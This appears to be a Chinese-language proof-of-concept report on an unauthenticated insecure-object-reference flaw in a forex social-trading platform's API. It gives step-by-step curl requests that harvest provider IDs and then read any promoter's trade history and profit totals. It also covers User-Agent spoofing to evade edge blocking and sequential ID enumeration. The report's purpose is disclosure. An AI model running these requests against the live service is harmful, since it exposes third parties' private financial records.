# /social/front/provider/orderRecord 未认证访问（provideId 自报 → 任意推广人成交明细与盈亏）

## 1. 前置
- 直连 `https://open.wetradefx-cn.com`，**必须 `--noproxy '*'`**（走代理池/本地代理会被边缘 403 或拿到代理页，造成假阴性）。
- 普通桌面浏览器 UA；Headless UA 会被边缘直接 403。
- 无需 Cookie / Bearer / 任何签名。

## 2. 完整链路（4 步，全部只读）

### 2.1 匿名取真实 provideId（不靠猜）
```bash
curl -sS -k --noproxy '*' \
  -H 'User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/130.0.0.0 Safari/537.36' \
  -H 'Accept: application/json, text/plain, */*' \
  -H 'Origin: https://portal2.wetradefx-cn.com' \
  'https://open.wetradefx-cn.com/social/official/legends/getLatest'
```
期望：`HTTP 200 {"code":0,"data":{"top10":[{"provideId":22028,"userId":79645,"provideLogin":7222694,"providerName":"...","profitRate":125.8288}, ...]}}`

### 2.2 读该推广人的逐笔成交明细
```bash
curl -sS -k --noproxy '*' -A '<桌面UA>' \
  'https://open.wetradefx-cn.com/social/front/provider/orderRecord?provideId=22028&current=1&size=10'
```
期望：`HTTP 200 {"code":0,"data":{"records":[{"symbol":"XAUUSD.pro","cmd":0,"volume":"0.01","openTime":"2026-05-29T14:07:43.000Z","openPrice":"4523.76","closeTime":"2026-05-29T14:26:55.000Z","closePrice":"4527.89","commission":"-0.07","profit":"4.13","netProfit":"4.06","comment":""}, ...],"total":36,"size":10,"current":1,"pages":4}}`
（`cmd` 0=买 1=卖；`comment` 可含客户端下单标识）

### 2.3 读该推广人的累计盈亏 / 成交量
```bash
curl -sS -k --noproxy '*' -A '<桌面UA>' \
  'https://open.wetradefx-cn.com/social/front/provider/orderRecord/stat?provideId=22028'
```
期望：`HTTP 200 {"code":0,"data":{"totalProfit":"63039.69","totalNetProfit":"63039.69","totalVolume":"16.63","currency":null}}`
实测对照：provideId=27343 → 52462.15 / 133.73；22045 → 31393.61 / 492.60。

### 2.4 阴性对照 + 同族对照（必做，排除假阳性）
```bash
# a) 不存在的 id：证明数据范围由客户端自报标识决定
curl -sS -k --noproxy '*' -A '<桌面UA>' \
  'https://open.wetradefx-cn.com/social/front/provider/orderRecord?provideId=99999999&current=1&size=10'
# 期望 200 {"code":0,"data":{"records":[],"total":0,"size":0,"current":0,"pages":0}}
curl -sS -k --noproxy '*' -A '<桌面UA>' \
  'https://open.wetradefx-cn.com/social/front/provider/orderRecord/stat?provideId=99999999'
# 期望 200 {"totalProfit":"0.00","totalNetProfit":null,"totalVolume":"0.00","currency":"USD"}

# b) 同族仍在认证链后的端点：证明这是白名单缺口而非全站无鉴权
curl -sS -k -i --noproxy '*' -A '<桌面UA>' \
  'https://open.wetradefx-cn.com/social/front/provider/incomeDetails/v2?provideId=&promoterId=&promoterFlag=false'
# 期望 401 {"code":401,"message":"Full authentication is required to access this resource"}
curl -sS -k -i --noproxy '*' -A '<桌面UA>' \
  'https://open.wetradefx-cn.com/social/__nonexist_probe__'
# 期望 404（排除边缘对任意路径兜底 200）
```

## 3. 判据汇总
| 现象 | 结论 |
|---|---|
| orderRecord 200 且 `data.total > 0` 且 records 含 symbol/profit | 未认证读他人成交明细（实锤） |
| 同 provideId 的 stat 200 且 totalProfit 非 0 | 未认证读他人盈亏汇总（实锤） |
| provideId=99999999 返回 total=0 / totalProfit=0.00 | 负控成立：范围由客户端自报 id 决定，非公开常量 |
| 同族 incomeDetails / followInfo 匿名 401 | 该域是鉴权白名单缺口，不是整站无鉴权 |
| 不存在的路径 404 | 200 不是边缘兜底页 |

## 4. 失败时的常见原因
1. 走了本地代理或代理池 → 403 / 代理页；一律加 `--noproxy '*'`。
2. 用了 Headless/curl 默认 UA → 边缘 403；换成桌面浏览器 UA。
3. provideId 抄错或该推广人无成交 → `total=0`，这是空数据不是被拦截，别误判为修复。
4. 只测了 incomeDetails 等 401 端点就下「该域已鉴权」结论 → 漏报，必须逐端点对照。
5. `current/size` 参数 omission 也可能 200，但只有 records 非空才证明数据面可达。

## 5. 影响面（只读）
单一 provideId 即可无凭据枚举某推广人的全部历史成交与累计盈亏；provideId 为小整数（2 万 / 2.7 万量级）可顺序枚举，构成对平台推广人业绩数据的批量抓取。写/资金面不涉及（本组接口全为 GET 只读）。
